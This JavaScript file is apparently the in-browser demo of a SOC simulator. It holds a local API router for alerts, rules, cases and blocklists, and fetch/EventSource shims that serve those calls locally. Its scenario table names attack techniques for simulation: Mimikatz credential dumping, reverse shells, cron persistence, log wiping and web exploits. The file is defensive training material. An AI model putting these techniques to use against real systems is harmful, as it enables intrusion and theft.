  const SCENARIOS = {
    ssh_bruteforce: ['SSH brute force + compromise', 'T1110, T1078'], port_scan: ['Network port scan', 'T1046'],
    web_attack: ['Web recon + SQLi/XSS/LFI/RCE/Log4Shell', 'T1595, T1190, T1505.003'],
    windows_intrusion: ['Windows kill chain (PowerShell, Mimikatz, persistence, PsExec)', 'T1059.001, T1003.001, T1098, T1021'],
    linux_privesc: ['Linux post-exploitation (sudo, reverse shell, cron, log wipe)', 'T1548, T1059.004, T1053, T1070'],
    c2_beacon: ['C2 beaconing to threat-intel IOC', 'T1071, T1571'], benign: ['Benign background noise', '-'], apt_campaign: ['Full APT campaign (all stages, one actor)', 'multi'],
  };

  // ------------------------------------------------------------------ API router
  const START = now();
  const stats = () => {
    const al = [...db.alerts.values()], cnt = (arr, k) => arr.reduce((m, x) => (m[x[k]] = (m[x[k]] || 0) + 1, m), {});
    return { events_total: db.events.length, events_24h: db.events.length, alerts_total: al.length, alerts_open: al.filter(a => ['new', 'investigating'].includes(a.status)).length,
      alerts_by_severity: cnt(al, 'severity'), alerts_by_status: cnt(al, 'status'), findings_total: db.findings.length, findings_by_severity: cnt(db.findings, 'severity'),
      cases_open: [...db.cases.values()].filter(c => c.status !== 'closed').length, scans_total: db.scans.length, rules: engine.rules.length,
      blocked_ips: Object.values(soar.blocked).filter(e => e > now()).length, dry_run: true };
  };
  const top = (vals, n = 10) => Object.entries(vals.filter(Boolean).reduce((m, v) => (m[v] = (m[v] || 0) + 1, m), {})).sort((a, b) => b[1] - a[1]).slice(0, n);
  const clone = o => JSON.parse(JSON.stringify(o));
  class HttpErr extends Error { constructor(code, msg) { super(msg); this.code = code; } }

  function route(method, path, q, body) {
    let m;
    if (path === '/api/health') return { status: 'ok', mode: 'browser-demo', uptime_s: Math.round(now() - START), rules: engine.rules.length, playbooks: DATA.playbooks.length, dry_run: true, scope: ['(demo) live scanning disabled in the browser'] };
    if (path === '/api/stats') return stats();
    if (path === '/api/ingest' && method === 'POST') return { ingested: (body.lines || []).filter(l => ingest(l, body.parser || 'auto', body.source || 'api')).length };
    if (path === '/api/events') { const lim = +(q.get('limit') || 200), s = q.get('q'); let ev = db.events; if (s) ev = ev.filter(e => e.raw.includes(s)); return ev.slice(-lim).reverse(); }
    if (path === '/api/alerts') { const lim = +(q.get('limit') || 200), st = q.get('status'), sv = q.get('severity');
      return [...db.alerts.values()].filter(a => (!st || a.status === st) && (!sv || a.severity === sv)).sort((a, b) => b.ts - a.ts).slice(0, lim); }
    if ((m = path.match(/^\/api\/alerts\/([\w-]+)$/))) {
      const a = db.alerts.get(m[1]); if (!a) throw new HttpErr(404, 'Not Found');
      if (method === 'PATCH') { if (body.status) a.status = body.status; if (body.assignee) a.assignee = body.assignee; if (body.note) a.notes.push({ ts: now(), text: body.note }); publish('alert', { ...a, _new: false }); return a; }
      const ids = new Set(a.event_ids.slice(-50)); return { ...a, events: db.events.filter(e => ids.has(e.id)) };
    }
    if (path === '/api/rules') return engine.rules.map(r => ({ id: r.id, title: r.title, severity: r.severity, mitre: r.mitre, type: r.type, enabled: r.enabled, hits: r.hits, description: r.description, tags: r.tags }));
    if ((m = path.match(/^\/api\/rules\/([\w-]+)\/toggle$/))) { const r = engine.rules.find(x => x.id === m[1]); if (!r) throw new HttpErr(404, 'Not Found'); r.enabled = !r.enabled; return { id: r.id, enabled: r.enabled }; }
    if (path === '/api/reload') { const hits = Object.fromEntries(engine.rules.map(r => [r.id, r.hits])); loadRules(); engine.rules.forEach(r => r.hits = hits[r.id] || 0); loadIocs(); return { rules: engine.rules.length, playbooks: DATA.playbooks.length, iocs: DATA.iocs.length }; }
    if (path === '/api/mitre') { const c = {}; for (const a of db.alerts.values()) for (const t of a.mitre) c[t] = (c[t] || 0) + 1; return c; }
    if (path === '/api/top') { const al = [...db.alerts.values()]; return { src_ip: top(al.map(a => a.fields.src_ip)), host: top(al.map(a => a.fields.host)), rule: top(al.map(a => a.rule_id)) }; }
    if (path === '/api/cases') return [...db.cases.values()].sort((a, b) => b.ts - a.ts);
    if ((m = path.match(/^\/api\/cases\/([\w-]+)$/)) && method === 'PATCH') {
      const c = db.cases.get(m[1]); if (!c) throw new HttpErr(404, 'Not Found');
      if (body.status) c.status = body.status; if (body.assignee) c.assignee = body.assignee;
      c.timeline.push({ ts: now(), text: body.note || `updated: status=${c.status}` }); publish('case', c); return c;
    }
    if (path === '/api/playbooks') return DATA.playbooks;
    if (path === '/api/blocklist') return Object.keys(soar.blocked).filter(ip => soar.blocked[ip] > now()).join('\n');
    if (path === '/api/scenarios') return Object.entries(SCENARIOS).map(([id, [name, mitre]]) => ({ id, name, mitre }));
    if (path === '/api/simulate' && method === 'POST') {
      if (!SCENARIOS[body.scenario]) throw new HttpErr(400, 'unknown scenario');
      const sim = new Sim(Math.max(0, Math.min(+body.delay || 0, 2)), 'sim:' + body.scenario);
      sim[body.scenario]().catch(e => console.error(e)); return { started: body.scenario };
    }
    if (path === '/api/scans' && method === 'POST')
      throw new HttpErr(403, 'Live scanning cannot run on GitHub Pages: browsers cannot open raw TCP sockets or bypass CORS. ' +
        'The scans listed below were produced by the real Python scanner in GitHub Actions against the bundled vulnerable lab. Clone the repo and run "python -m socsim serve" to scan your own authorised targets.');
    if (path === '/api/scans') return db.scans;
    if ((m = path.match(/^\/api\/scans\/([\w-]+)$/))) { const s = db.scans.find(x => x.id === m[1]); if (!s) throw new HttpErr(404, 'Not Found'); return { ...s, findings: db.findings.filter(f => f.scan_id === s.id) }; }
    if (path === '/api/findings') return db.findings;
    if (path === '/api/reset' && method === 'POST') {
      db.events.length = 0; db.alerts.clear(); db.cases.clear(); soar.blocked = {}; engine.windows.clear(); engine.open.clear(); engine.seq.clear(); engine.rules.forEach(r => r.hits = 0);
      return { reset: true };
    }
    throw new HttpErr(404, 'Not Found');
  }

  // ------------------------------------------------------------------ fetch / EventSource shims
  const realFetch = window.fetch.bind(window);
  window.fetch = async (input, init = {}) => {
    const url = new URL(typeof input === 'string' ? input : input.url, location.href);
    const i = url.pathname.indexOf('/api/');
    if (i < 0) return realFetch(input, init);
    const path = url.pathname.slice(i), method = (init.method || 'GET').toUpperCase();
    let body = {}; try { body = init.body ? JSON.parse(init.body) : {}; } catch { }
    await sleep(0);
    try {
      const res = route(method, path, url.searchParams, body);
      return new Response(typeof res === 'string' ? res : JSON.stringify(clone(res)), { status: 200, headers: { 'Content-Type': typeof res === 'string' ? 'text/plain' : 'application/json' } });
    } catch (e) {
      if (!(e instanceof HttpErr)) console.error(e);
      return new Response(JSON.stringify({ detail: e.message }), { status: e.code || 500, headers: { 'Content-Type': 'application/json' } });
    }
  };
  const RealES = window.EventSource;
  window.EventSource = function (url) {
    if (!String(url).includes('/api/')) return new RealES(url);
    const es = { onopen: null, onmessage: null, onerror: null, close() { const k = subs.indexOf(fn); if (k >= 0) subs.splice(k, 1); } };
    const fn = (topic, data) => es.onmessage && es.onmessage({ data: JSON.stringify({ topic, data: clone(data) }) });
    subs.push(fn); setTimeout(() => es.onopen && es.onopen(), 50); return es;
  };

  // report links point at the static reports generated in CI
  window.SOCSIM_REPORT_URL = (id, fmt) => `reports/${encodeURIComponent(id)}.${fmt}`;

  // ------------------------------------------------------------------ boot
  loadIocs(); loadRules();
  window.SOCSIM_DEMO = { ingest, route, engine, db, run: (s, d = 0.04) => new Sim(d, 'sim:' + s)[s]() };

  document.addEventListener('DOMContentLoaded', () => {
    const bar = document.createElement('div');
    bar.id = 'demobar';
    bar.innerHTML = `<b>LIVE DEMO</b> &middot; the detection engine, SOAR and attack simulator run <b>entirely in your browser</b>. VAPT results are from the real scanner in CI. ` +
      `For real log ingestion and live scanning, <a href="${DATA.repo}" target="_blank" rel="noopener">self-host it from GitHub</a>. ` +
      `<button id="demorun">&#9654; Replay APT campaign</button>`;
    bar.style.cssText = 'background:linear-gradient(90deg,#1b2a3d,#2a1b2f);color:#d7dee8;padding:8px 20px;font:13px system-ui,sans-serif;border-bottom:1px solid #2c3a4d;display:flex;gap:6px;align-items:center;flex-wrap:wrap';
    document.body.prepend(bar);
    const st = document.createElement('style');
    st.textContent = '#demobar a{color:#4fb3ff} #demobar button{margin-left:auto;background:#4fb3ff;color:#04121f;border:0;border-radius:6px;padding:5px 12px;font-weight:700;cursor:pointer}';
    document.head.appendChild(st);
    document.getElementById('demorun').onclick = () => window.SOCSIM_DEMO.run('apt_campaign');
    setTimeout(() => window.SOCSIM_DEMO.run('apt_campaign', 0.06), 1200);   // state is in-memory: every visit starts with a live attack
  });
})();
